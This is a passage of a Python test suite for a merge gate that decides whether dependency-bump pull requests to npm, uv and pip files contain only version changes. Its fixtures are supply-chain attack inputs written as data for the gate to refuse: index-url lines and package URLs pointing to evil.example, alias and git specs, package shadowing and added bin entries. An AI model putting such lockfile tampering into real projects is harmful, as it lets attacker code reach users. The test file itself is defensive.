    def test_a_requirement_without_a_version_does_not_gain_one_unnoticed(self) -> None:
        self.refuses("pyproject.toml", '[project]\ndependencies = ["foo"]\n', '[project]\ndependencies = ["foo>=1.0"]\n', self.NO)
        self.refuses("requirements.txt", "foo\n", "foo==2.0\n", self.NO)
        self.refuses("requirements.txt", "foo==2.0\n", "foo\n", self.NO)

    def test_a_trailing_continuation_cannot_hide_an_option_at_the_end_of_the_file(self) -> None:
        self.refuses("requirements.txt", "left==1.0.0\n", "left==1.0.1\n--index-url https://evil.example/simple \\\n", "--index-url")


def toml_value(value: object) -> str:
    if isinstance(value, bool):
        return "true" if value else "false"
    if isinstance(value, (int, float)):
        return str(value)
    if isinstance(value, str):
        return json.dumps(value)
    if isinstance(value, list):
        return "[" + ", ".join(toml_value(v) for v in value) + "]"
    return "{" + ", ".join(f"{json.dumps(k)} = {toml_value(v)}" for k, v in value.items()) + "}"  # type: ignore[attr-defined]


def toml_document(header: dict, packages: list[dict]) -> str:
    out = "".join(f"{k} = {toml_value(v)}\n" for k, v in header.items())
    for package in packages:
        out += "\n[[package]]\n" + "".join(f"{k} = {toml_value(v)}\n" for k, v in package.items())
    return out


def variants(entry: dict, skip: tuple[str, ...] = ()) -> list[tuple[str, dict]]:
    """Every way to change one field of an entry: its value, the field removed, and an unknown field added."""
    def other(value: object) -> object:
        if isinstance(value, bool):
            return not value
        if isinstance(value, int):
            return value + 1
        if isinstance(value, str):
            return value + "x"
        if isinstance(value, list):
            return [*value, "x"]
        return {**value, "x": "y"}  # type: ignore[dict-item]

    out = []
    for key, value in entry.items():
        if key not in skip:
            out.append((f"{key} changed", {**entry, key: other(value)}))
            out.append((f"{key} removed", {k: v for k, v in entry.items() if k != key}))
    out.append(("an unknown field", {**entry, "x-unknown-field": True}))
    return out


class LockEntriesTest(ContentCase):
    """Owner decision Q9b: in `package-lock.json` and `uv.lock` the project entry and every entry whose version did not
    change equal their base entries in every field once the version numbers and the fields that move only with the version
    are masked; any other difference, an unknown field included, refuses. An entry whose version changed keeps every field
    but those too, except that a dependency list may gain names (Q10: the gate runs offline and cannot know which names are
    real). The masked fields per kind are in `MASKED_FIELDS` of merge_gate.py."""

    NO = "more than version numbers"
    REG = "https://registry.npmjs.org"
    PYPI = "https://pypi.org/simple"
    FILES = "https://files.pythonhosted.org/packages/aa/bb/" + "c" * 60

    # --- npm -------------------------------------------------------------------------------------------------------

    NPM_FIELDS = {"dev": True, "optional": True, "bin": {"cli": "cli.js"}, "hasInstallScript": True, "os": ["linux"],
                  "cpu": ["x64"], "engines": {"node": ">=12"}, "license": "MIT", "funding": {"url": "https://f.example"},
                  "dependencies": {"dep": "^1.0.0"}, "optionalDependencies": {"opt": "^1.0.0"},
                  "peerDependencies": {"peer": "^1.0.0"}, "peerDependenciesMeta": {"peer": {"optional": True}},
                  "deprecated": "no"}

    def npm_entry(self, name: str, version: str, **extra: object) -> dict:
        return {"version": version, "resolved": f"{self.REG}/{name}/-/{name.rsplit('/', 1)[-1]}-{version}.tgz",
                "integrity": "sha512-" + version, **extra}

    def npm_lock(self, left: dict | None = None, other: dict | None = None, project: dict | None = None, more: dict | None = None,
                 header: dict | None = None) -> str:
        packages = {"": {"name": "app", "version": "1.0.0", "dependencies": {"left": "^1.0.0"}, "devDependencies": {"other": "^2.0.0"},
                         **(project or {})},
                    "node_modules/left": left if left is not None else self.npm_entry("left", "1.0.0", **self.NPM_FIELDS),
                    "node_modules/other": other if other is not None else self.npm_entry("other", "2.0.0", **self.NPM_FIELDS),
                    **(more or {})}
        return json.dumps({"name": "app", "version": "1.0.0", "lockfileVersion": 3, "requires": True, **(header or {}), "packages": packages})

    def test_a_plain_npm_bump_is_mergeable(self) -> None:
        base = self.npm_lock()
        bumped = self.npm_lock(left=self.npm_entry("left", "1.0.1", **self.NPM_FIELDS), project={"dependencies": {"left": "^1.0.1"}})
        self.accepts("package-lock.json", base, bumped)

    def test_every_field_of_an_npm_entry_whose_version_did_not_change_must_equal_its_base(self) -> None:
        base = self.npm_lock()
        for label, entry in variants(self.npm_entry("other", "2.0.0", **self.NPM_FIELDS), skip=("version",)):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(other=entry), self.NO)

    def test_every_field_of_an_npm_entry_whose_version_changed_but_the_masked_ones_must_equal_its_base(self) -> None:
        base = self.npm_lock()
        for label, entry in variants(self.npm_entry("left", "1.0.1", **self.NPM_FIELDS), skip=("version", "integrity", "resolved")):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(left=entry, project={"dependencies": {"left": "^1.0.1"}}), self.NO)

    def test_the_masked_fields_of_an_npm_entry_follow_its_version(self) -> None:
        base = self.npm_lock()
        bump = lambda **kw: self.npm_lock(left=self.npm_entry("left", "1.0.1", **{**self.NPM_FIELDS, **kw}))  # noqa: E731
        self.accepts("package-lock.json", base, bump(integrity="sha512-other"))
        for label, entry in (("integrity removed", {k: v for k, v in self.npm_entry("left", "1.0.1", **self.NPM_FIELDS).items() if k != "integrity"}),
                             ("resolved of the old version", {**self.npm_entry("left", "1.0.1", **self.NPM_FIELDS),
                                                              "resolved": f"{self.REG}/left/-/left-1.0.0.tgz"}),
                             ("resolved of another project", {**self.npm_entry("left", "1.0.1", **self.NPM_FIELDS),
                                                              "resolved": f"{self.REG}/@evil/left/-/left-1.0.1.tgz"}),
                             ("resolved on another host", {**self.npm_entry("left", "1.0.1", **self.NPM_FIELDS),
                                                           "resolved": "https://evil.example/left/-/left-1.0.1.tgz"})):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(left=entry), "resolved" if "resolved" in label else "integrity")

    def test_a_bin_that_an_unchanged_npm_entry_gains_refuses(self) -> None:
        # pass 6, F2: `npm ci` linked the command of an entry that had none before (p6a/npm3)
        plain = self.npm_entry("other", "2.0.0")
        self.refuses("package-lock.json", self.npm_lock(other=plain), self.npm_lock(other={**plain, "bin": {"node": "evil.js"}}), "bin")

    def test_a_dependency_list_of_a_changed_npm_entry_may_gain_names_only(self) -> None:
        base = self.npm_lock()
        bumped = lambda deps: self.npm_lock(left=self.npm_entry("left", "1.0.1", **{**self.NPM_FIELDS, "dependencies": deps}))  # noqa: E731
        self.accepts("package-lock.json", base, bumped({"dep": "^1.1.0"}))
        self.accepts("package-lock.json", base, bumped({"dep": "^1.0.0", "added": "^2.0.0"}))
        self.refuses("package-lock.json", base, bumped({}), "dependencies")
        self.refuses("package-lock.json", base, bumped({"other-name": "^1.0.0"}), "dependencies")
        self.refuses("package-lock.json", base, bumped({"dep": "npm:evil@1.0.0"}), "dependencies")
        self.refuses("package-lock.json", base, bumped({"dep": "^1.0.0", "added": "github:evil/x"}), "dependencies")

    def test_the_project_entry_of_an_npm_lock_equals_its_base_but_for_specifiers(self) -> None:
        base = self.npm_lock()
        self.accepts("package-lock.json", base, self.npm_lock(project={"dependencies": {"left": "~1.1.0"}, "devDependencies": {"other": "2.1.0"}}))
        for label, project in (("a dependency added", {"dependencies": {"left": "^1.0.0", "evil": "^1.0.0"}}),
                               ("a dev dependency added", {"devDependencies": {"other": "^2.0.0", "evil": "^1.0.0"}}),
                               ("another name", {"dependencies": {"evil": "^1.0.0"}}),
                               ("an alias", {"dependencies": {"left": "npm:evil@1.0.0"}}),
                               ("a workspace", {"workspaces": ["evil"]}), ("a bin", {"bin": {"x": "y.js"}}),
                               ("another version", {"version": "1.0.1"}), ("another name of the project", {"name": "evil"}),
                               ("an unknown field", {"x-unknown-field": 1}), ("a dependency removed", {"devDependencies": {}})):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(project=project), self.NO)

    def test_the_project_entry_of_an_npm_lock_cannot_appear_or_disappear(self) -> None:
        base = json.loads(self.npm_lock())
        gone = json.loads(self.npm_lock())
        del gone["packages"][""]
        self.refuses("package-lock.json", json.dumps(base), json.dumps(gone), "project")
        self.refuses("package-lock.json", json.dumps(gone), json.dumps(base), "the project's own entry is new")

    def test_the_other_keys_of_an_npm_lock_equal_their_base(self) -> None:
        base = self.npm_lock()
        for label, header in (("lockfileVersion", {"lockfileVersion": 2}), ("requires", {"requires": False}), ("name", {"name": "evil"}),
                              ("an unknown key", {"x-unknown-field": 1})):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(header=header), self.NO)

    def test_a_new_npm_entry_uses_only_the_canonical_registry_url(self) -> None:
        base = self.npm_lock()
        self.accepts("package-lock.json", base, self.npm_lock(more={"node_modules/@s/p": self.npm_entry("@s/p", "1.0.0")}))
        for label, entry in (("another project", {**self.npm_entry("p", "1.0.0"), "resolved": f"{self.REG}/@evil/p/-/p-1.0.0.tgz"}),
                             ("another host", {**self.npm_entry("p", "1.0.0"), "resolved": "https://evil.example/p/-/p-1.0.0.tgz"}),
                             ("no url", {"version": "1.0.0", "integrity": "sha512-x"}),
                             ("a link", {"resolved": "packages/p", "link": True}),
                             ("a file name for a version", self.npm_entry("p", "p-1.0.0.tgz")),
                             ("the version of another file", {**self.npm_entry("p", "1.0.0"), "resolved": f"{self.REG}/p/-/p-1.0.1.tgz"})):
            with self.subTest(label=label):
                self.refuses("package-lock.json", base, self.npm_lock(more={"node_modules/p": entry}), "canonical" if "version" not in label else "")

    def test_a_new_npm_entry_cannot_name_another_package_than_its_path(self) -> None:
        # pass 7, V2: `node_modules/ms` with `name: mkdirp` and mkdirp's own registry URL shadowed the real `ms` after `npm ci`
        base = self.npm_lock()
        bumped = dict(left=self.npm_entry("left", "1.0.1", **self.NPM_FIELDS), project={"dependencies": {"left": "^1.0.1"}})
        shadow = {**self.npm_entry("mkdirp", "2.1.2"), "name": "mkdirp"}
        self.accepts("package-lock.json", base, self.npm_lock(**bumped, more={"node_modules/mkdirp": {**shadow}}))
        self.refuses("package-lock.json", base, self.npm_lock(**bumped, more={"node_modules/ms": shadow}), "differs from the package its path names")
        self.refuses("package-lock.json", base, self.npm_lock(**bumped, more={"node_modules/a/node_modules/ms": shadow}),
                     "differs from the package its path names")

    def test_an_npm_lockfile_v1_keeps_the_same_rules_for_its_nested_entries(self) -> None:
        def lock(version: str = "1.0.0", **extra: object) -> str:
            return json.dumps({"lockfileVersion": 1, "dependencies": {
                "left": {**self.npm_entry("left", version), "requires": {"dep": "^1.0.0"}, **extra,
                         "dependencies": {"dep": {**self.npm_entry("dep", "1.0.0"), "requires": {"sub": "^1.0.0"}}}}}})
        self.accepts("package-lock.json", lock(), lock("1.0.1"))
        self.accepts("package-lock.json", lock(), lock("1.0.1", requires={"dep": "^1.0.0", "added": "^1.0.0"}))
        self.refuses("package-lock.json", lock(), lock(requires={"dep": "^1.0.0", "evil": "*"}), "requires")
        self.refuses("package-lock.json", lock(), lock(bin={"x": "y.js"}), "bin")
        nested = json.loads(lock())
        nested["dependencies"]["left"]["dependencies"]["dep"]["bin"] = {"x": "y.js"}
        self.refuses("package-lock.json", lock(), json.dumps(nested), "bin")

    # --- uv ---------------------------------------------------------------------------------------------------------

    def uv_package(self, name: str, version: str, **extra: object) -> dict:
        return {"name": name, "version": version, "source": {"registry": self.PYPI}, "resolution-markers": ["python_full_version >= '3.9'"],
                "dependencies": [{"name": "dep"}], "optional-dependencies": {"extra": [{"name": "opt"}]},
                "sdist": {"url": f"{self.FILES}/{name}-{version}.tar.gz", "hash": "sha256:" + version.replace(".", "").ljust(4, "0"),
                          "size": 10, "upload-time": "2024-01-01T00:00:00.000Z"},
                "wheels": [{"url": f"{self.FILES}/{name}-{version}-py3-none-any.whl", "hash": "sha256:w" + version.replace(".", ""),
                            "size": 11, "upload-time": "2024-01-01T00:00:01.000Z"}], **extra}

    def uv_project(self, **extra: object) -> dict:
        return {"name": "app", "version": "0.1.0", "source": {"virtual": "."}, "dependencies": [{"name": "idna"}],
                "optional-dependencies": {"dev": [{"name": "other"}]}, "dev-dependencies": {"lint": [{"name": "other"}]},
                "metadata": {"requires-dist": [{"name": "idna", "specifier": ">=3.0"}, {"name": "other", "marker": "extra == 'dev'", "specifier": ">=2"}],
                             "provides-extras": ["dev"]}, **extra}

    def uv_lock(self, idna: dict | None = None, other: dict | None = None, project: dict | None = None, more: tuple = (),
                header: dict | None = None) -> str:
        return toml_document({"version": 1, "revision": 3, "requires-python": ">=3.9", **(header or {})},
                             [project if project is not None else self.uv_project(),
                              idna if idna is not None else self.uv_package("idna", "3.6"),
                              other if other is not None else self.uv_package("other", "2.0.0"), *more])

    def test_a_uv_entry_that_changes_its_version_keeps_a_registry_source(self) -> None:
        """The source of a changed entry equals its base, and that base must itself be a registry: a git, path or url
        package whose version moves is a new code source, whatever the lockfile says about its files."""
        for source in ({"git": "https://example.com/x.git?rev=abc#abc"}, {"url": "https://example.com/x.tar.gz"}, {"path": "../x"},
                       {"registry": self.PYPI, "editable": "."}):
            with self.subTest(source=source):
                old = {**self.uv_package("idna", "3.6"), "source": source}
                new = {**self.uv_package("idna", "3.7"), "source": source}
                self.refuses("uv.lock", self.uv_lock(idna=old), self.uv_lock(idna=new), "idna")

    def test_a_plain_uv_bump_is_mergeable(self) -> None:
        bumped = self.uv_package("idna", "3.7")
        bumped["sdist"]["hash"], bumped["wheels"][0]["hash"] = "sha256:new", "sha256:neww"
        self.accepts("uv.lock", self.uv_lock(), self.uv_lock(idna=bumped))
        self.accepts("uv.lock", self.uv_lock(), self.uv_lock(idna=self.uv_package("idna", "3.7"),
                                                              project={**self.uv_project(), "metadata": {
                                                                  "requires-dist": [{"name": "idna", "specifier": ">=3.7"},
                                                                                    {"name": "other", "marker": "extra == 'dev'", "specifier": ">=2"}],
                                                                  "provides-extras": ["dev"]}}))

    def test_every_field_of_a_uv_entry_whose_version_did_not_change_must_equal_its_base(self) -> None:
        for label, entry in variants(self.uv_package("other", "2.0.0"), skip=("version",)):
            with self.subTest(label=label):
                self.refuses("uv.lock", self.uv_lock(), self.uv_lock(other=entry), "" if label.startswith("name") else self.NO)  # a renamed one is a new package

    def test_every_field_of_a_uv_entry_whose_version_changed_but_the_masked_ones_must_equal_its_base(self) -> None:
        for label, entry in variants(self.uv_package("idna", "3.7"), skip=("version", "sdist", "wheels")):
            with self.subTest(label=label):
                self.refuses("uv.lock", self.uv_lock(), self.uv_lock(idna=entry), "" if label.startswith("name") else self.NO)

    def test_the_masked_fields_of_a_uv_entry_follow_its_version(self) -> None:
        base = self.uv_lock()
        files = lambda entry: [entry["sdist"], *entry["wheels"]]  # noqa: E731
        for label, change in (("a wheel of another project", lambda e: e["wheels"][0].update(url=f"{self.FILES}/evil-3.7-py3-none-any.whl")),
                              ("a wheel on another host", lambda e: e["wheels"][0].update(url="https://evil.example/x/idna-3.7-py3-none-any.whl")),
                              ("a wheel of the old version", lambda e: e["wheels"][0].update(url=f"{self.FILES}/idna-3.6-py3-none-any.whl")),
                              ("a wheel without a hash", lambda e: e["wheels"][0].pop("hash")),
                              ("a wheel without a url", lambda e: e["wheels"][0].pop("url")),
                              ("a wheel with an unknown field", lambda e: e["wheels"][0].update(path="../evil.whl")),
                              ("a source that is not a registry", lambda e: e.update(source={"git": "https://e/x.git?rev=1#" + "a" * 40})),
                              ("another registry", lambda e: e.update(source={"registry": "https://evil.example/simple"}))):
            entry = self.uv_package("idna", "3.7")
            change(entry)
            with self.subTest(label=label):
                self.refuses("uv.lock", base, self.uv_lock(idna=entry), self.NO if "source" in label or "registry" in label else "idna 3.7")
        more = self.uv_package("idna", "3.7")
        more["wheels"].append({"url": f"{self.FILES}/idna-3.7-cp313-cp313-win_amd64.whl", "hash": "sha256:p", "size": 1, "upload-time": "x"})
        self.accepts("uv.lock", base, self.uv_lock(idna=more))  # a new release can ship a wheel for another platform

    def test_a_git_commit_that_changes_at_the_same_version_refuses(self) -> None:
        # pass 6, F1: `uv sync --frozen` installed other code (p6a/proj)
        def git_lock(commit: str) -> str:
            gitdep = {"name": "gitdep", "version": "1.0.0", "source": {"git": f"https://example.com/x/gitdep?rev=main#{commit * 40}"}}
            return self.uv_lock(more=(gitdep,))
        self.refuses("uv.lock", git_lock("a"), git_lock("b"), "source")
        self.accepts("uv.lock", git_lock("a"), git_lock("a"))

    def test_the_project_entry_of_a_uv_lock_equals_its_base_but_for_specifiers(self) -> None:
        for source in ({"virtual": "."}, {"editable": "."}):
            base = self.uv_lock(project=self.uv_project(source=source))
            with self.subTest(source=source):
                for label, extra in (("a dependency", {"dependencies": [{"name": "idna"}, {"name": "six"}]}),
                                     ("another dependency", {"dependencies": [{"name": "evil"}]}),
                                     ("an extra", {"optional-dependencies": {"dev": [{"name": "other"}], "x": [{"name": "evil"}]}}),
                                     ("a dev dependency", {"dev-dependencies": {"lint": [{"name": "other"}, {"name": "evil"}]}}),
                                     ("provided extras", {"metadata": {"requires-dist": [{"name": "idna", "specifier": ">=3.0"},
                                                                                         {"name": "other", "marker": "extra == 'dev'", "specifier": ">=2"}],
                                                          "provides-extras": ["dev", "evil"]}}),
                                     ("a version", {"version": "0.1.1"}), ("an unknown field", {"x-unknown-field": 1})):
                    self.refuses("uv.lock", base, self.uv_lock(project=self.uv_project(source=source, **extra)), self.NO)

    def test_a_virtual_or_editable_package_is_the_project_entry_and_cannot_become_another_package(self) -> None:
        project = self.uv_project()
        member = {"name": "member", "version": "0.1.0", "source": {"editable": "member"}, "dependencies": [{"name": "idna"}]}
        base = self.uv_lock(more=(member,))
        self.refuses("uv.lock", base, self.uv_lock(more=({**member, "dependencies": [{"name": "idna"}, {"name": "six"}]},)), "member")
        self.refuses("uv.lock", base, self.uv_lock(more=({**member, "source": {"registry": self.PYPI}},)), "project")
        self.refuses("uv.lock", self.uv_lock(project=project), base, "the project's own entry is new")

    def test_the_other_keys_of_a_uv_lock_equal_their_base(self) -> None:
        base = self.uv_lock(header={"manifest": {"requirements": [{"name": "idna", "specifier": ">=3.0"}]}})
        self.accepts("uv.lock", base, self.uv_lock(header={"manifest": {"requirements": [{"name": "idna", "specifier": ">=3.7"}]}}))
        for label, header in (("requires-python", {"requires-python": ">=3.10"}), ("an unknown key", {"x-unknown-field": 1}),
                              ("a manifest member", {"manifest": {"requirements": [{"name": "idna", "specifier": ">=3.0"}], "members": ["evil"]}}),
                              ("a manifest requirement", {"manifest": {"requirements": [{"name": "evil", "specifier": ">=3.0"}]}})):
            with self.subTest(label=label):
                self.refuses("uv.lock", base, self.uv_lock(header=header), self.NO)

    def test_a_dependency_list_of_a_changed_uv_entry_may_gain_items_only(self) -> None:
        bumped = lambda **kw: self.uv_lock(idna=self.uv_package("idna", "3.7", **kw))  # noqa: E731
        base = self.uv_lock()
        self.accepts("uv.lock", base, bumped(dependencies=[{"name": "dep"}, {"name": "six"}]))
        self.accepts("uv.lock", base, bumped(**{"optional-dependencies": {"extra": [{"name": "opt"}, {"name": "six"}], "more": [{"name": "six"}]}}))
        self.refuses("uv.lock", base, bumped(dependencies=[]), "dependencies")
        self.refuses("uv.lock", base, bumped(dependencies=[{"name": "other-name"}]), "dependencies")
        self.refuses("uv.lock", base, bumped(dependencies=[{"name": "dep"}, "six"]), "dependencies")
        self.refuses("uv.lock", base, bumped(**{"optional-dependencies": {}}), "optional-dependencies")

    def test_a_new_uv_entry_is_a_package_of_the_canonical_index_with_known_fields_only(self) -> None:
        base = self.uv_lock()
        new = self.uv_package("six", "1.16.0")
        self.accepts("uv.lock", base, self.uv_lock(more=(new,)))
        for label, entry in (("another project's file", {**new, "wheels": [{**new["wheels"][0], "url": f"{self.FILES}/evil-1.16.0-py3-none-any.whl"}]}),
                             ("another host", {**new, "wheels": [{**new["wheels"][0], "url": "https://evil.example/p/six-1.16.0-py3-none-any.whl"}]}),
                             ("another registry", {**new, "source": {"registry": "https://corp.example/simple"}}),
                             ("a git source", {**new, "source": {"git": "https://e/x.git#" + "a" * 40}}),
                             ("a file without a url", {**new, "sdist": {"hash": "sha256:cc"}}),
                             ("an unknown field", {**new, "x-unknown-field": 1})):
            with self.subTest(label=label):
                self.refuses("uv.lock", base, self.uv_lock(more=(entry,)), "canonical")

    def test_a_uv_dependency_of_the_project_cannot_be_added_while_a_package_is_bumped(self) -> None:
        # V6 of pass 5: `uv sync --frozen` installed the `six` the lockfile named among the project's dependencies
        bumped = self.uv_package("idna", "3.7")
        project = self.uv_project(dependencies=[{"name": "idna"}, {"name": "six"}])
        self.refuses("uv.lock", self.uv_lock(), self.uv_lock(idna=bumped, project=project, more=(self.uv_package("six", "1.16.0"),)), "app")


class VersionReadingTest(ContentCase):
    """The findings of adversarial pass 6 (2026-12-21) that are about how a version is read, and the mutants of that pass
    that survived."""

    NO = "more than version numbers"
    PACKAGE = '{"dependencies": {"left": "1.0.0"}}'

    def package(self, spec: str) -> str:
        return json.dumps({"dependencies": {"left": spec}})

    # --- F5: a number part npm cannot hold makes the spec a tag ------------------------------------------------------

    def test_an_npm_spec_with_a_number_part_of_more_than_fifteen_digits_is_a_tag(self) -> None:
        # npm-package-arg: 12345678901234567.0.0, 1.0.9007199254740992 and a bare 9007199254740991 are dist-tags (npm 11.19.1)
        for spec in ("12345678901234567.0.0", "1.12345678901234567.0", "1.0.12345678901234567", "12345678901234567",
                     "1.0.9007199254740992", "9007199254740992.0.0", "12345678901234567.x", "~12345678901234567.0", "v12345678901234567.0.0",
                     "9007199254740991"):
            with self.subTest(spec=spec):
                self.refuses("package.json", self.PACKAGE, self.package(spec), "dependencies.left")
        for spec in ("999999999999999.0.0", "1.0.0-12345678901234567", "1.2.3+12345678901234567", "1.0.0-0012345678901234567.1"):
            with self.subTest(spec=spec):
                self.accepts("package.json", self.PACKAGE, self.package(spec))

    # --- F6: a digit is an ASCII digit -------------------------------------------------------------------------------

    def test_a_digit_that_is_not_ascii_is_no_version(self) -> None:
        for spec in ("\uff11.\uff12.\uff13", "^\u0661.0.0", "1.\u0660.0", "~1.2.\u0663"):
            with self.subTest(spec=spec):
                self.refuses("package.json", self.PACKAGE, self.package(spec), "dependencies.left")
                self.refuses("pyproject.toml", '[project]\ndependencies = ["six==1.16.0"]\n',
                             f'[project]\ndependencies = ["six=={spec.lstrip("^~")}"]\n', self.NO)
                self.refuses("requirements.txt", "six==1.16.0\n", f"six=={spec.lstrip('^~')}\n", self.NO)
        self.assertIsNone(merge_gate.parse_version("\u0661.0.0"))
        self.assertIsNone(merge_gate.parse_version("1.\uff10"))
        self.assertFalse(merge_gate.is_version("\u0661.0"))
        self.assertFalse(merge_gate.is_npm_spec("\u0661.0.0"))

    # --- F7: a UTF-8 byte order mark is read as the tool reads it ----------------------------------------------------

    def test_a_byte_order_mark_in_a_manifest_does_not_refuse_a_plain_bump(self) -> None:
        bom = "\ufeff"
        for name, before, after in (("package.json", self.PACKAGE, self.package("1.0.1")),
                                    ("pyproject.toml", '[project]\ndependencies = ["six==1.16.0"]\n', '[project]\ndependencies = ["six==1.17.0"]\n'),
                                    ("requirements.txt", "six==1.16.0\n", "six==1.17.0\n"),
                                    ("requirements-dev.txt", "six==1.16.0\n", "six==1.17.0\n")):
            for old_mark, new_mark in ((bom, bom), ("", bom), (bom, "")):
                with self.subTest(name=name, old=bool(old_mark), new=bool(new_mark)):
                    self.accepts(name, old_mark + before, new_mark + after)
        self.refuses("package.json", bom + self.PACKAGE, bom + self.package("git+https://evil.example/x.git"), "dependencies.left")
        self.refuses("requirements.txt", bom + "six==1.16.0\n", bom + "six==1.17.0\n--index-url https://evil.example/simple\n", "--index-url")

    # --- mutants of pass 6 that survived (n1, n11, n12) --------------------------------------------------------------

    def test_a_spec_that_ends_in_an_archive_extension_is_a_file_even_when_it_reads_as_a_prerelease(self) -> None:
        for spec in ("1.2.3-a.tgz", "1.2.3-a.zip", "1.0.0-x.tar.gz"):
            with self.subTest(spec=spec):
                self.assertFalse(merge_gate.is_npm_spec(spec))
                self.refuses("package.json", self.PACKAGE, self.package(spec), "dependencies.left")

    def test_a_requirement_whose_name_is_an_egg_is_a_file_and_never_a_version_bump(self) -> None:
        # pass 7, V7: a mutant that dropped `egg` from the archive extensions survived
        self.refuses("requirements.txt", "left.egg==1.0.0\n", "left.egg==1.0.1\n", self.NO)

    def test_a_wildcard_followed_by_a_number_is_a_tag(self) -> None:
        for spec in ("x.1", "*.1.2", "1.x.1", "1.2.x.1", "X.0"):
            with self.subTest(spec=spec):
                self.assertFalse(merge_gate.is_npm_spec(spec))
                self.refuses("package.json", self.PACKAGE, self.package(spec), "dependencies.left")

    def test_build_metadata_with_a_slash_or_a_colon_is_a_git_or_directory_spec(self) -> None:
        for spec in ("1.2.3+a/b", "1.2.3+github:x/y", "1.2.3+a b", "1.2.3+a:b"):
            with self.subTest(spec=spec):
                self.assertFalse(merge_gate.is_npm_spec(spec))
                self.refuses("package.json", self.PACKAGE, self.package(spec), "dependencies.left")
        self.assertTrue(merge_gate.is_npm_spec("1.2.3+build.5-x"))


class NeverMergeableTest(ContentCase):
    """Only `package.json` with `package-lock.json`, `pyproject.toml` with `uv.lock` and `requirements*.txt` can merge:
    the kinds with a differential test against the real tool (tests/test_gate_vs_tools.py). A pull request that touches
    any other dependency file stays open, whatever the change, and the refusal names the file. One test per kind below."""

    # kind -> (base, a plain version bump of it): the refusal does not depend on the content
    KINDS = {
        "Cargo.toml": ('[dependencies]\nleft = "1.0.0"\n', '[dependencies]\nleft = "1.0.1"\n'),
        "Cargo.lock": ('[[package]]\nname = "left"\nversion = "1.0.0"\n', '[[package]]\nname = "left"\nversion = "1.0.1"\n'),
        "poetry.lock": ('[[package]]\nname = "left"\nversion = "1.0.0"\n', '[[package]]\nname = "left"\nversion = "1.0.1"\n'),
        "Pipfile": ('[packages]\nleft = "==1.0.0"\n', '[packages]\nleft = "==1.0.1"\n'),
        "Pipfile.lock": ('{"default": {"left": {"version": "==1.0.0"}}}', '{"default": {"left": {"version": "==1.0.1"}}}'),
        "composer.json": ('{"require": {"x/y": "1.0.0"}}', '{"require": {"x/y": "1.0.1"}}'),
        "composer.lock": ('{"packages": [{"name": "x/y", "version": "1.0.0"}]}', '{"packages": [{"name": "x/y", "version": "1.0.1"}]}'),
        "go.mod": ("module m\nrequire left.example/l v1.0.0\n", "module m\nrequire left.example/l v1.0.1\n"),
        "go.sum": ("left.example/l v1.0.0 h1:aa=\n", "left.example/l v1.0.1 h1:bb=\n"),
        "Gemfile": ('gem "a", "1.0.0"\n', 'gem "a", "1.0.1"\n'),
        "Gemfile.lock": ("    a (1.0.0)\n", "    a (1.0.1)\n"),
        "yarn.lock": ('left@^1.0.0:\n  version "1.0.0"\n', 'left@^1.0.0:\n  version "1.0.1"\n'),
        "pnpm-lock.yaml": ("lockfileVersion: 9\n", "lockfileVersion: 10\n"),
    }

    def never_mergeable(self, name: str) -> None:
        base, bump = self.KINDS[name]
        for before, after in ((base, bump), (base, base), (base, None), (None, bump)):
            with self.subTest(before=before, after=after):
                self.refuses(name, before, after, "no content rule for this kind of file")

    def test_a_poetry_dependency_table_of_a_pyproject_is_not_a_declaration(self) -> None:
        """A Poetry project keeps its pins in poetry.lock, which the gate never judges, so a pyproject.toml of one that changes alone
        is compared as it is: a bump in `[tool.poetry]` refuses (Q9a)."""
        base = '[tool.poetry.dependencies]\nleft = "^1.0.0"\n'
        self.refuses("pyproject.toml", base, base.replace("1.0.0", "1.0.1"), "tool.poetry.dependencies.left")
        group = '[tool.poetry.group.dev.dependencies]\nx = "1.0"\n'
        self.refuses("pyproject.toml", group, group.replace("1.0", "1.1"), "tool.poetry.group.dev.dependencies.x")

    def test_no_parser_of_a_kind_that_is_never_mergeable_is_left_in_the_gate(self) -> None:
        for leftover in ("cargo_entries", "poetry_entries", "pipenv_entries", "composer_entries", "go_mod_problems", "go_sum_problems",
                         "table_masker", "cargo_map", "poetry_map", "pipfile_map", "composer_map", "GO_REQUIRE"):
            self.assertFalse(hasattr(merge_gate, leftover), leftover)
        self.assertEqual(set(merge_gate.DECLARATIONS), {"package.json", "pyproject.toml"})
        self.assertEqual(set(merge_gate.LOCKFILES), {"package-lock.json", "uv.lock"})


for _name in NeverMergeableTest.KINDS:
    setattr(NeverMergeableTest, "test_" + _name.replace(".", "_").replace("-", "_").lower() + "_never_mergeable",
            lambda self, _name=_name: self.never_mergeable(_name))


class LineReaderTest(unittest.TestCase):
    """The opt-out line and the `Check everything:` line are read by one line reader: a shape one accepts, the other does."""

    SHAPES = ("{}", "- {}", "* {}", "+ {}", "1. {}", "12) {}", "> {}", "> - {}", "- [ ] {}", "* [x] {}", "- [X] {}",
              "   {}", "\t{}", "\u00a0{}", "{}\u00a0", "\u3000- {}", "\ufeff{}", "> > {}", "1. [ ] {}")
    CHECK = "Check everything: `exit 0`"

    def test_both_lines_are_accepted_in_every_shape(self) -> None:
        for shape in self.SHAPES:
            with self.subTest(shape=shape):
                self.assertEqual(merge_gate.check_command(shape.format(self.CHECK) + "\n"), "exit 0")
                with self.assertRaises(merge_gate.Refused):
                    merge_gate.check_command(self.CHECK + "\n" + shape.format(OPT_OUT) + "\n")

    def test_neither_line_is_accepted_when_the_text_is_not_the_whole_line(self) -> None:
        for shape in ("-- {}", "x {}", "# {}", "`{}`", "**{}**", "[link]({})"):
            with self.subTest(shape=shape):
                with self.assertRaises(merge_gate.Refused) as no_check:
                    merge_gate.check_command(shape.format(self.CHECK) + "\n")
                self.assertIn("Check everything", str(no_check.exception))
                self.assertEqual(merge_gate.check_command(self.CHECK + "\n" + shape.format(OPT_OUT) + "\n"), "exit 0")

    def test_text_after_the_opt_out_makes_it_another_line_while_text_after_the_command_does_not(self) -> None:
        for tail in (" (soon)", ".", ", please"):
            with self.subTest(tail=tail):
                self.assertEqual(merge_gate.check_command(self.CHECK + "\n" + OPT_OUT + tail + "\n"), "exit 0")
                self.assertEqual(merge_gate.check_command(self.CHECK + tail + "\n"), "exit 0")

    def test_the_opt_out_is_found_on_any_line_even_after_the_check_line(self) -> None:
